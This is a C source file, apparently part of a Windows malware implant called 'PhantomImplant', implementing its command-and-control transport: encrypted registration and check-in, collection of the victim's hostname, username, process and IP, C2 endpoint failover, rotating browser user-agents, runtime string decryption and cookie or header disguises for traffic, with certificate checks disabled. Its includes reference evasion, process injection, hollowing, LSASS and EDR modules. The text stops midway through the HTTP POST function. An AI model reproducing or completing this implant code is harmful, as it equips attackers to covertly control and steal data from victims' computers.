/**
 * PhantomImplant - C2 Transport Module
 *
 * Implements the Phantom C2 protocol in C:
 *   Registration: RSA-OAEP-SHA256 key exchange → AES-256-GCM session
 *   Check-in:     AES-256-GCM encrypted envelopes over HTTPS
 *   Wire format:  JSON { "data": "<base64(envelope)>", "ts": <unix_ts> }
 *   Envelope:     [Version:1][Type:1][KeyID:8][PayloadLen:4][Payload:N]
 *   Serialization: Minimal msgpack (maps with string keys)
 *
 * Endpoints:
 *   POST /api/v1/auth   → Registration
 *   POST /api/v1/status → Check-in + task retrieval
 *
 * Built from Phantom C2 Go source (transport.go, envelope.go, crypto/)
 */

#include "transport.h"
#include "api.h"
#include "msgpack.h"
#include "strings.h"
#include "evasion.h"
#include "injection.h"
#include "hollowing.h"
#include "lsass.h"
#include "sandbox.h"
#include "edr.h"
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <shlobj.h>
#include <stdio.h>
#include <time.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "crypt32.lib")

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// =============================================
// Globals
// =============================================
static HINTERNET g_hSession  = NULL;
static HINTERNET g_hConnect  = NULL;
static IMPLANT_CONFIG g_Config = { 0 };
static BOOL g_bUseHTTPS = FALSE;

// Endpoint failover table (comma-separated list in szServerURL)
#define MAX_C2_ENDPOINTS 8

typedef struct _C2_ENDPOINT {
    WCHAR         wszHost[256];
    INTERNET_PORT nPort;
    BOOL          bHttps;
} C2_ENDPOINT, *PC2_ENDPOINT;

static C2_ENDPOINT g_Endpoints[MAX_C2_ENDPOINTS];
static DWORD g_dwEndpointCount = 0;
static DWORD g_dwCurrentEndpoint = 0;

#ifndef PROFILE_USER_AGENT
static const CHAR* g_UserAgents[] = {
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
};
#define NUM_USER_AGENTS (sizeof(g_UserAgents) / sizeof(g_UserAgents[0]))
#endif

// =============================================
// Base64 encode (Windows CryptBinaryToStringA)
// =============================================
DWORD Base64Encode(IN PBYTE pInput, IN DWORD dwInputLen, OUT PCHAR pOutput, IN DWORD dwOutputLen) {
    DWORD dwSize = dwOutputLen;
    if (!CryptBinaryToStringA(pInput, dwInputLen, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, pOutput, &dwSize))
        return 0;
    return dwSize;
}

// =============================================
// Base64 decode
// =============================================
DWORD Base64Decode(IN PCHAR pInput, IN DWORD dwInputLen, OUT PBYTE pOutput, IN DWORD dwOutputLen) {
    DWORD dwSize = dwOutputLen;
    if (!CryptStringToBinaryA(pInput, dwInputLen, CRYPT_STRING_BASE64, pOutput, &dwSize, NULL, NULL))
        return 0;
    return dwSize;
}

// =============================================
// SHA-256 → first 8 bytes = KeyID
// =============================================
VOID ComputeKeyID(IN PBYTE pKey, OUT PBYTE pKeyID) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    BYTE bHash[32] = { 0 };

    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
    BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
    BCryptHashData(hHash, pKey, AES_KEY_SIZE, 0);
    BCryptFinishHash(hHash, bHash, 32, 0);

    memcpy(pKeyID, bHash, SESSION_KEYID_SIZE);

    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
}

// =============================================
// AES-256-GCM Encrypt (nonce prepended to output)
// Output: [12-byte nonce][ciphertext + 16-byte tag]
// =============================================
BOOL AesGcmEncrypt(IN PBYTE pKey, IN PBYTE pPlain, IN DWORD dwPlainSize,
                   OUT PBYTE* ppCipher, OUT DWORD* pdwCipherSize) {

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    BOOL bRet = FALSE;

    BYTE bNonce[AES_GCM_NONCE_SIZE];
    BYTE bTag[AES_GCM_TAG_SIZE];
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;

    // Generate random nonce
    BCryptGenRandom(NULL, bNonce, AES_GCM_NONCE_SIZE, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(status)) goto _Done;

    status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PBYTE)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    if (!NT_SUCCESS(status)) goto _Done;

    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, pKey, AES_KEY_SIZE, 0);
    if (!NT_SUCCESS(status)) goto _Done;

    // Setup GCM auth info
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = bNonce;
    authInfo.cbNonce = AES_GCM_NONCE_SIZE;
    authInfo.pbTag = bTag;
    authInfo.cbTag = AES_GCM_TAG_SIZE;

    // Encrypt
    DWORD dwCipherLen = 0;
    PBYTE pCipherBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwPlainSize);
    if (!pCipherBuf) goto _Done;

    status = BCryptEncrypt(hKey, pPlain, dwPlainSize, &authInfo, NULL, 0, pCipherBuf, dwPlainSize, &dwCipherLen, 0);
    if (!NT_SUCCESS(status)) {
        HeapFree(GetProcessHeap(), 0, pCipherBuf);
        goto _Done;
    }

    // Build output: [nonce][ciphertext][tag]
    DWORD dwTotalSize = AES_GCM_NONCE_SIZE + dwCipherLen + AES_GCM_TAG_SIZE;
    PBYTE pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwTotalSize);
    if (!pOutput) {
        HeapFree(GetProcessHeap(), 0, pCipherBuf);
        goto _Done;
    }

    memcpy(pOutput, bNonce, AES_GCM_NONCE_SIZE);
    memcpy(pOutput + AES_GCM_NONCE_SIZE, pCipherBuf, dwCipherLen);
    memcpy(pOutput + AES_GCM_NONCE_SIZE + dwCipherLen, bTag, AES_GCM_TAG_SIZE);

    HeapFree(GetProcessHeap(), 0, pCipherBuf);

    *ppCipher = pOutput;
    *pdwCipherSize = dwTotalSize;
    bRet = TRUE;

_Done:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return bRet;
}

// =============================================
// AES-256-GCM Decrypt
// Input: [12-byte nonce][ciphertext][16-byte tag]
// =============================================
BOOL AesGcmDecrypt(IN PBYTE pKey, IN PBYTE pCipher, IN DWORD dwCipherSize,
                   OUT PBYTE* ppPlain, OUT DWORD* pdwPlainSize) {

    if (dwCipherSize < AES_GCM_NONCE_SIZE + AES_GCM_TAG_SIZE)
        return FALSE;

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    BOOL bRet = FALSE;

    PBYTE pNonce = pCipher;
    DWORD dwDataLen = dwCipherSize - AES_GCM_NONCE_SIZE - AES_GCM_TAG_SIZE;
    PBYTE pData = pCipher + AES_GCM_NONCE_SIZE;
    PBYTE pTag = pCipher + AES_GCM_NONCE_SIZE + dwDataLen;

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;

    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(status)) goto _Done;

    status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PBYTE)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    if (!NT_SUCCESS(status)) goto _Done;

    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, pKey, AES_KEY_SIZE, 0);
    if (!NT_SUCCESS(status)) goto _Done;

    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = pNonce;
    authInfo.cbNonce = AES_GCM_NONCE_SIZE;
    authInfo.pbTag = pTag;
    authInfo.cbTag = AES_GCM_TAG_SIZE;

    PBYTE pPlainBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwDataLen);
    if (!pPlainBuf) goto _Done;

    DWORD dwPlainLen = 0;
    status = BCryptDecrypt(hKey, pData, dwDataLen, &authInfo, NULL, 0, pPlainBuf, dwDataLen, &dwPlainLen, 0);
    if (!NT_SUCCESS(status)) {
        HeapFree(GetProcessHeap(), 0, pPlainBuf);
        goto _Done;
    }

    *ppPlain = pPlainBuf;
    *pdwPlainSize = dwPlainLen;
    bRet = TRUE;

_Done:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return bRet;
}

// =============================================
// RSA-OAEP-SHA256 Encrypt
// =============================================
BOOL RsaOaepEncrypt(IN PBYTE pPubKeyDer, IN DWORD dwPubKeyLen,
                    IN PBYTE pPlain, IN DWORD dwPlainSize,
                    OUT PBYTE* ppCipher, OUT DWORD* pdwCipherSize) {

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    BOOL bRet = FALSE;

    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_RSA_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(status)) goto _Done;

    // Import DER-encoded public key
    status = BCryptImportKeyPair(hAlg, NULL, BCRYPT_RSAPUBLIC_BLOB, &hKey, pPubKeyDer, dwPubKeyLen, 0);
    if (!NT_SUCCESS(status)) {
        // Try PKCS1 format
        // Decode DER to CERT_PUBLIC_KEY_INFO first
        CERT_PUBLIC_KEY_INFO* pPubKeyInfo = NULL;
        DWORD dwPubKeyInfoLen = 0;

        if (CryptDecodeObjectEx(X509_ASN_ENCODING, X509_PUBLIC_KEY_INFO,
            pPubKeyDer, dwPubKeyLen, CRYPT_DECODE_ALLOC_FLAG, NULL, &pPubKeyInfo, &dwPubKeyInfoLen)) {

            if (!CryptImportPublicKeyInfoEx2(X509_ASN_ENCODING, pPubKeyInfo, 0, NULL, &hKey)) {
                LocalFree(pPubKeyInfo);
                goto _Done;
            }
            LocalFree(pPubKeyInfo);
        } else {
            goto _Done;
        }
    }

    // OAEP padding with SHA-256
    BCRYPT_OAEP_PADDING_INFO padInfo = { BCRYPT_SHA256_ALGORITHM, NULL, 0 };

    // Get required output size
    DWORD dwCipherLen = 0;
    status = BCryptEncrypt(hKey, pPlain, dwPlainSize, &padInfo, NULL, 0, NULL, 0, &dwCipherLen, BCRYPT_PAD_OAEP);
    if (!NT_SUCCESS(status)) goto _Done;

    PBYTE pCipherBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwCipherLen);
    if (!pCipherBuf) goto _Done;

    status = BCryptEncrypt(hKey, pPlain, dwPlainSize, &padInfo, NULL, 0, pCipherBuf, dwCipherLen, &dwCipherLen, BCRYPT_PAD_OAEP);
    if (!NT_SUCCESS(status)) {
        HeapFree(GetProcessHeap(), 0, pCipherBuf);
        goto _Done;
    }

    *ppCipher = pCipherBuf;
    *pdwCipherSize = dwCipherLen;
    bRet = TRUE;

_Done:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return bRet;
}

// =============================================
// Build Envelope bytes: [Ver:1][Type:1][KeyID:8][Len:4][Payload:N]
// =============================================
static DWORD BuildEnvelope(BYTE bVersion, BYTE bType, PBYTE pKeyID, PBYTE pPayload, DWORD dwPayloadLen, PBYTE pOutput) {
    DWORD offset = 0;
    pOutput[offset++] = bVersion;
    pOutput[offset++] = bType;
    memcpy(pOutput + offset, pKeyID, SESSION_KEYID_SIZE);
    offset += SESSION_KEYID_SIZE;

    // Big-endian payload length
    pOutput[offset++] = (BYTE)((dwPayloadLen >> 24) & 0xFF);
    pOutput[offset++] = (BYTE)((dwPayloadLen >> 16) & 0xFF);
    pOutput[offset++] = (BYTE)((dwPayloadLen >> 8) & 0xFF);
    pOutput[offset++] = (BYTE)(dwPayloadLen & 0xFF);

    memcpy(pOutput + offset, pPayload, dwPayloadLen);
    offset += dwPayloadLen;
    return offset;
}

// =============================================
// Wrap envelope in JSON: {"data":"<base64>","ts":<unix>}
// =============================================
static DWORD WrapForHTTP(PBYTE pEnvelope, DWORD dwEnvLen, PCHAR pJsonOutput, DWORD dwJsonSize) {
    // Base64 encode the envelope
    CHAR szBase64[8192] = { 0 };
    DWORD dwB64Len = Base64Encode(pEnvelope, dwEnvLen, szBase64, sizeof(szBase64));
    if (dwB64Len == 0) return 0;

    // Build JSON
    DWORD dwWritten = (DWORD)sprintf_s(pJsonOutput, dwJsonSize,
        "{\"data\":\"%s\",\"ts\":%lld}", szBase64, (long long)time(NULL));
    return dwWritten;
}

// =============================================
// Stable implant identifier persisted under %TEMP%\.ph-c.id
// Used by the server to merge re-registrations of the same implant instead
// of creating duplicate agent entries. The legacy shared .ph-implant.id file
// (which collided with the Go implant on the same host) is migrated once and
// then removed.
// =============================================
static CHAR g_szImplantID[40] = { 0 };

static BOOL ReadImplantIDFile(LPCSTR szPath) {
    HANDLE hFile = CreateFileA(szPath, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    CHAR szBuf[64] = { 0 };
    DWORD dwRead = 0;
    BOOL bOk = FALSE;
    if (ReadFile(hFile, szBuf, sizeof(szBuf) - 1, &dwRead, NULL) && dwRead > 0) {
        while (dwRead > 0 && (szBuf[dwRead - 1] == '\r' || szBuf[dwRead - 1] == '\n' ||
                              szBuf[dwRead - 1] == ' '))
            szBuf[--dwRead] = '\0';
        if (dwRead >= 8 && dwRead < sizeof(g_szImplantID)) {
            memcpy(g_szImplantID, szBuf, dwRead + 1);
            bOk = TRUE;
        }
    }
    CloseHandle(hFile);
    return bOk;
}

static VOID WriteImplantIDFile(LPCSTR szPath) {
    if (!szPath || szPath[0] == '\0') return;
    HANDLE hOut = CreateFileA(szPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hOut != INVALID_HANDLE_VALUE) {
        DWORD dwWritten = 0;
        WriteFile(hOut, g_szImplantID, (DWORD)strlen(g_szImplantID), &dwWritten, NULL);
        CloseHandle(hOut);
    }
}

static PCHAR GetImplantID(VOID) {
    if (g_szImplantID[0] != '\0') return g_szImplantID;

    CHAR szPath[MAX_PATH] = { 0 };
    CHAR szLegacy[MAX_PATH] = { 0 };
    CHAR szTemp[MAX_PATH] = { 0 };
    if (GetTempPathA(MAX_PATH, szTemp)) {
        sprintf(szPath, "%s.ph-c.id", szTemp);
        sprintf(szLegacy, "%s.ph-implant.id", szTemp);
    }

    if (szPath[0] != '\0' && ReadImplantIDFile(szPath))
        return g_szImplantID;

    // One-time migration from the legacy shared identifier file
    if (szLegacy[0] != '\0' && ReadImplantIDFile(szLegacy)) {
        WriteImplantIDFile(szPath);
        DeleteFileA(szLegacy);
        return g_szImplantID;
    }

    BYTE bRand[16] = { 0 };
    if (BCryptGenRandom(NULL, bRand, sizeof(bRand), BCRYPT_USE_SYSTEM_PREFERRED_RNG) != 0)
        return g_szImplantID;

    static const CHAR hex[] = "0123456789abcdef";
    for (int i = 0; i < 16; i++) {
        g_szImplantID[i * 2]     = hex[(bRand[i] >> 4) & 0xF];
        g_szImplantID[i * 2 + 1] = hex[bRand[i] & 0xF];
    }
    g_szImplantID[32] = '\0';

    WriteImplantIDFile(szPath);
    return g_szImplantID;
}

// =============================================
// Minimal msgpack encoder for registration
// Encodes a flat map of string keys → string values
// =============================================
static DWORD MsgpackEncodeRegistration(
    PCHAR szHostname, PCHAR szUsername, PCHAR szOS, PCHAR szArch,
    DWORD dwPID, PCHAR szProcessName, PCHAR szInternalIP, PCHAR szImplantID,
    PBYTE pOutput, DWORD dwOutputSize) {

    DWORD offset = 0;

    // fixmap with 8 entries: 0x88
    pOutput[offset++] = 0x80 | 8;

    // Helper macro: write fixstr key + fixstr value
    #define MSGPACK_STR(key, val) do { \
        DWORD klen = (DWORD)strlen(key); \
        DWORD vlen = (DWORD)strlen(val); \
        pOutput[offset++] = 0xA0 | (klen & 0x1F); \
        memcpy(pOutput + offset, key, klen); offset += klen; \
        if (vlen <= 31) { \
            pOutput[offset++] = 0xA0 | (vlen & 0x1F); \
        } else { \
            pOutput[offset++] = 0xD9; \
            pOutput[offset++] = (BYTE)vlen; \
        } \
        memcpy(pOutput + offset, val, vlen); offset += vlen; \
    } while(0)

    // Write key-value pairs (runtime-decrypted field names)
    #define MSGPACK_ENC_STR(encArr, encLen, val) do { \
        CHAR _k[32]; memcpy(_k, encArr, encLen + 1); \
        DecryptString(_k, encLen); \
        MSGPACK_STR(_k, val); \
        ZeroString(_k, encLen); \
    } while(0)

    MSGPACK_ENC_STR(g_EncHostname, ENC_HOSTNAME_LEN, szHostname);
    MSGPACK_ENC_STR(g_EncUsername, ENC_USERNAME_LEN, szUsername);
    MSGPACK_ENC_STR(g_EncOs, ENC_OS_LEN, szOS);
    MSGPACK_ENC_STR(g_EncArch, ENC_ARCH_LEN, szArch);

    // PID as uint32: decrypted key + uint32 value
    {
        CHAR pidKey[8]; memcpy(pidKey, g_EncPid, ENC_PID_LEN + 1);
        DecryptString(pidKey, ENC_PID_LEN);
        DWORD klen = ENC_PID_LEN;
        pOutput[offset++] = 0xA0 | klen;
        memcpy(pOutput + offset, pidKey, klen); offset += klen;
        ZeroString(pidKey, ENC_PID_LEN);
        pOutput[offset++] = 0xCE; // uint32
        pOutput[offset++] = (BYTE)((dwPID >> 24) & 0xFF);
        pOutput[offset++] = (BYTE)((dwPID >> 16) & 0xFF);
        pOutput[offset++] = (BYTE)((dwPID >> 8) & 0xFF);
        pOutput[offset++] = (BYTE)(dwPID & 0xFF);
    }

    MSGPACK_ENC_STR(g_EncProcessName, ENC_PROCESS_NAME_LEN, szProcessName);
    MSGPACK_ENC_STR(g_EncInternalIp, ENC_INTERNAL_IP_LEN, szInternalIP);
    MSGPACK_ENC_STR(g_EncImplantId, ENC_IMPLANT_ID_LEN, szImplantID);
    #undef MSGPACK_ENC_STR

    #undef MSGPACK_STR
    return offset;
}

// =============================================
// Collect system information
// =============================================
VOID CollectSysInfo(PCHAR szHostname, PCHAR szUsername, PCHAR szOS,
                           PCHAR szArch, DWORD* pdwPID, PCHAR szProcessName, PCHAR szIP) {
    DWORD dwSize;

    // Hostname
    dwSize = MAX_COMPUTERNAME_LENGTH + 1;
    GetComputerNameA(szHostname, &dwSize);

    // Username
    dwSize = 256;
    GetUserNameA(szUsername, &dwSize);

    // OS
    strcpy(szOS, "windows");

    // Arch
#ifdef _WIN64
    strcpy(szArch, "amd64");
#else
    strcpy(szArch, "x86");
#endif

    // PID
    *pdwPID = GetCurrentProcessId();

    // Process name (just use our own exe name)
    GetModuleFileNameA(NULL, szProcessName, MAX_PATH);
    // Extract just the filename
    PCHAR pSlash = strrchr(szProcessName, '\\');
    if (pSlash) memmove(szProcessName, pSlash + 1, strlen(pSlash + 1) + 1);

    // Internal IP — first non-loopback IPv4 address via GetAdaptersInfo.
    strcpy(szIP, "127.0.0.1");
    ULONG ulBufLen = sizeof(IP_ADAPTER_INFO);
    PIP_ADAPTER_INFO pAdapters = (PIP_ADAPTER_INFO)HeapAlloc(GetProcessHeap(), 0, ulBufLen);
    if (pAdapters && GetAdaptersInfo(pAdapters, &ulBufLen) == ERROR_BUFFER_OVERFLOW) {
        HeapFree(GetProcessHeap(), 0, pAdapters);
        pAdapters = (PIP_ADAPTER_INFO)HeapAlloc(GetProcessHeap(), 0, ulBufLen);
    }
    if (pAdapters && GetAdaptersInfo(pAdapters, &ulBufLen) == NO_ERROR) {
        for (PIP_ADAPTER_INFO p = pAdapters; p; p = p->Next) {
            for (PIP_ADDR_STRING ip = &p->IpAddressList; ip; ip = ip->Next) {
                if (ip->IpAddress.String[0] != '0' &&
                    strncmp(ip->IpAddress.String, "127.", 4) != 0) {
                    strcpy(szIP, ip->IpAddress.String);
                    break;
                }
            }
            if (strncmp(szIP, "127.", 4) != 0)
                break;
        }
    }
    if (pAdapters)
        HeapFree(GetProcessHeap(), 0, pAdapters);
}

// =============================================
// Endpoint failover helpers
// =============================================
static BOOL ConnectEndpoint(DWORD dwIndex) {
    if (dwIndex >= g_dwEndpointCount) return FALSE;

    if (g_hConnect) {
        WinHttpCloseHandle(g_hConnect);
        g_hConnect = NULL;
    }

    g_bUseHTTPS = g_Endpoints[dwIndex].bHttps;
    g_hConnect = WinHttpConnect(g_hSession, g_Endpoints[dwIndex].wszHost,
                                g_Endpoints[dwIndex].nPort, 0);
    if (!g_hConnect) return FALSE;

    g_dwCurrentEndpoint = dwIndex;
    return TRUE;
}

// Rotate to the next endpoint; returns FALSE when no alternate is reachable.
static BOOL TransportFailover(VOID) {
    if (g_dwEndpointCount < 2) return FALSE;

    for (DWORD i = 1; i < g_dwEndpointCount; i++) {
        DWORD dwNext = (g_dwCurrentEndpoint + i) % g_dwEndpointCount;
        if (ConnectEndpoint(dwNext)) return TRUE;
    }
    return FALSE;
}

// URL-safe base64 (no padding) for profile data transforms
static DWORD Base64UrlEncode(PBYTE pIn, DWORD dwInLen, PCHAR pOut, DWORD dwOutSize) {
    if (!Base64Encode(pIn, dwInLen, pOut, dwOutSize)) return 0;
    DWORD n = (DWORD)strlen(pOut);
    while (n > 0 && pOut[n - 1] == '=')
        pOut[--n] = '\0';
    for (DWORD i = 0; i < n; i++) {
        if (pOut[i] == '+') pOut[i] = '-';
        else if (pOut[i] == '/') pOut[i] = '_';
    }
    return n;
}

// =============================================
// HTTP POST to server (single attempt, current endpoint)
// Applies the profile's client data transform (body / cookie / header / uri).
// =============================================
static BOOL HttpPostOnce(PCHAR szPath, PBYTE pBody, DWORD dwBodyLen, PBYTE* ppResponse, DWORD* pdwResponseLen) {

    HINTERNET hRequest = NULL;
    BOOL bRet = FALSE;
    PBYTE pSendBody = pBody;
    DWORD dwSendLen = dwBodyLen;
    PCHAR pTransformBuf = NULL;
    PCHAR pExtraHeader = NULL;
    WCHAR* pwszExtra = NULL;
    CHAR szPathBuf[512] = { 0 };
    strncpy(szPathBuf, szPath, sizeof(szPathBuf) - 1);

#if defined(PROFILE_DATA_TRANSFORM) && (PROFILE_DATA_TRANSFORM != 0)
    {
        const CHAR* szParam = "sess";
#ifdef PROFILE_PARAM_NAME
        szParam = PROFILE_PARAM_NAME;
#endif
        DWORD dwEncSize = (dwBodyLen * 4 / 3) + 16;
#if PROFILE_DATA_TRANSFORM == 3
        if (dwEncSize > 350) return FALSE; // query-string transform has URL length limits
#endif
        pTransformBuf = (PCHAR)HeapAlloc(GetProcessHeap(), 0, dwEncSize);
        if (!pTransformBuf) return FALSE;
        if (!Base64UrlEncode(pBody, dwBodyLen, pTransformBuf, dwEncSize)) {
            HeapFree(GetProcessHeap(), 0, pTransformBuf);
            return FALSE;
        }
        DWORD dwEncLen = (DWORD)strlen(pTransformBuf);
#if PROFILE_DATA_TRANSFORM == 1
        pExtraHeader = (PCHAR)HeapAlloc(GetProcessHeap(), 0, strlen(szParam) + dwEncLen + 16);
        if (!pExtraHeader) { HeapFree(GetProcessHeap(), 0, pTransformBuf); return FALSE; }
        sprintf(pExtraHeader, "Cookie: %s=%s", szParam, pTransformBuf);
        pSendBody = NULL; dwSendLen = 0;
#elif PROFILE_DATA_TRANSFORM == 2
        pExtraHeader = (PCHAR)HeapAlloc(GetProcessHeap(), 0, strlen(szParam) + dwEncLen + 16);
        if (!pExtraHeader) { HeapFree(GetProcessHeap(), 0, pTransformBuf); return FALSE; }
        sprintf(pExtraHeader, "%s: %s", szParam, pTransformBuf);
        pSendBody = NULL; dwSendLen = 0;
#elif PROFILE_DATA_TRANSFORM == 3
        sprintf(szPathBuf + strlen(szPathBuf), "%s%s=%s",
                strchr(szPathBuf, '?') ? "&" : "?", szParam, pTransformBuf);
        pSendBody = NULL; dwSendLen = 0;
#endif
    }
#endif

    // Convert path to wide string
    WCHAR wszPath[1024] = { 0 };
    MultiByteToWideChar(CP_UTF8, 0, szPathBuf, -1, wszPath, 1024);

    // Pick User-Agent (decrypt profile override if generated, else rotate defaults)
    WCHAR wszUA[512] = { 0 };
#ifdef PROFILE_USER_AGENT_LEN
    CHAR szProfileUA[PROFILE_USER_AGENT_LEN + 1];
    memcpy(szProfileUA, g_EncProfileUA, PROFILE_USER_AGENT_LEN + 1);
    DecryptProfileString(szProfileUA, PROFILE_USER_AGENT_LEN);
    MultiByteToWideChar(CP_UTF8, 0, szProfileUA, -1, wszUA, 512);
    ZeroString(szProfileUA, PROFILE_USER_AGENT_LEN);
#elif defined(PROFILE_USER_AGENT)
    MultiByteToWideChar(CP_UTF8, 0, PROFILE_USER_AGENT, -1, wszUA, 512);
#else
    MultiByteToWideChar(CP_UTF8, 0, g_UserAgents[GetTickCount() % NUM_USER_AGENTS], -1, wszUA, 512);
#endif

    // Use HTTPS flag only if server URL starts with https://
    DWORD dwReqFlags = g_bUseHTTPS ? WINHTTP_FLAG_SECURE : 0;
    hRequest = WinHttpOpenRequest(g_hConnect, L"POST", wszPath, NULL, WINHTTP_NO_REFERER,
                                  WINHTTP_DEFAULT_ACCEPT_TYPES, dwReqFlags);
    if (!hRequest) goto _Done;

    // Ignore certificate errors for HTTPS (self-signed C2 certs)
    if (g_bUseHTTPS) {
        DWORD dwSecFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                        SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                        SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                        SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwSecFlags, sizeof(dwSecFlags));
    }

    // Set headers (Content-Type decrypted at runtime)
    CHAR szCT[64]; memcpy(szCT, g_EncContentType, ENC_CONTENT_TYPE_LEN + 1);
    DecryptString(szCT, ENC_CONTENT_TYPE_LEN);
    WCHAR wszCT[64] = { 0 };
    MultiByteToWideChar(CP_UTF8, 0, szCT, -1, wszCT, 64);
    ZeroString(szCT, ENC_CONTENT_TYPE_LEN);
    WinHttpAddRequestHeaders(hRequest, wszCT, -1, WINHTTP_ADDREQ_FLAG_ADD);

    WCHAR wszUAHeader[600] = { 0 };
    wsprintfW(wszUAHeader, L"User-Agent: %s", wszUA);
    WinHttpAddRequestHeaders(hRequest, wszUAHeader, -1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    if (pExtraHeader) {
        DWORD dwExtraLen = (DWORD)strlen(pExtraHeader);
        pwszExtra = (WCHAR*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (dwExtraLen + 2) * sizeof(WCHAR));
        if (!pwszExtra) goto _Done;
        MultiByteToWideChar(CP_UTF8, 0, pExtraHeader, -1, pwszExtra, dwExtraLen + 2);
        WinHttpAddRequestHeaders(hRequest, pwszExtra, -1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    }

    // Send request
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, pSendBody, dwSendLen, dwSendLen, 0))
        goto _Done;

    if (!WinHttpReceiveResponse(hRequest, NULL))
        goto _Done;

    // Non-2xx (CDN error page, blocked request, etc.) counts as a failure
    // so the caller fails over to the next endpoint.
    DWORD dwStatus = 0, dwStatusSize = sizeof(dwStatus);
    if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &dwStatus, &dwStatusSize,
                            WINHTTP_NO_HEADER_INDEX)) {
        if (dwStatus < 200 || dwStatus >= 300)
            goto _Done;
    }

    // Read response
    DWORD dwTotalRead = 0;
    DWORD dwBufSize = 4096;
    PBYTE pBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwBufSize);
    if (!pBuf) goto _Done;

    DWORD dwBytesRead = 0;
    while (WinHttpReadData(hRequest, pBuf + dwTotalRead, dwBufSize - dwTotalRead - 1, &dwBytesRead)) {
        if (dwBytesRead == 0) break;
        dwTotalRead += dwBytesRead;
        if (dwTotalRead >= dwBufSize - 256) {
            dwBufSize *= 2;
            PBYTE pNew = (PBYTE)HeapReAlloc(GetProcessHeap(), 0, pBuf, dwBufSize);
            if (!pNew) { HeapFree(GetProcessHeap(), 0, pBuf); goto _Done; }
            pBuf = pNew;
        }
    }
    pBuf[dwTotalRead] = '\0';

    *ppResponse = pBuf;
    *pdwResponseLen = dwTotalRead;
    bRet = TRUE;

_Done:
    if (hRequest) WinHttpCloseHandle(hRequest);
    ZeroMemory(wszUA, sizeof(wszUA));
    ZeroMemory(wszUAHeader, sizeof(wszUAHeader));
